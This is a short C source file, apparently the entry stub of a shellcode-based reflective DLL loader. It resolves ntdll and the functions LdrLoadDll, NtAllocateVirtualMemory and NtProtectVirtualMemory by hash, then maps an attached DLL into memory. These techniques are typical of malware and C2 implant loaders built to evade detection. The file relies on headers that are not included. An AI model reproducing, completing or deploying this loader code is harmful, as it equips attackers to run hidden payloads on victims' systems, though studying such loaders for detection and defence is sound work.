#include <MugenMapShellcode.h>
#include <MugenApiResolve.h>
#include <ntdef.h>

SEC( text, B ) VOID Entry( VOID )
{
    INSTANCE Instance        = { 0 };
    HMODULE  KaynLibraryLdr  = NULL;
    PVOID    Ntdll           = NULL;

    KaynLibraryLdr = KaynCaller();

    Ntdll = MugenModuleByHash( NTDLL_HASH );
    Instance.Modules.Ntdll = ( UINT_PTR ) Ntdll;

    Instance.Win32.LdrLoadDll              = MugenExportByHash( Ntdll, SYS_LDRLOADDLL );
    Instance.Win32.NtAllocateVirtualMemory = MugenExportByHash( Ntdll, SYS_NTALLOCATEVIRTUALMEMORY );
    Instance.Win32.NtProtectVirtualMemory  = MugenExportByHash( Ntdll, SYS_NTPROTECTEDVIRTUALMEMORY );

    MugenMapAttachedDllStage0( &Instance, KaynLibraryLdr );
}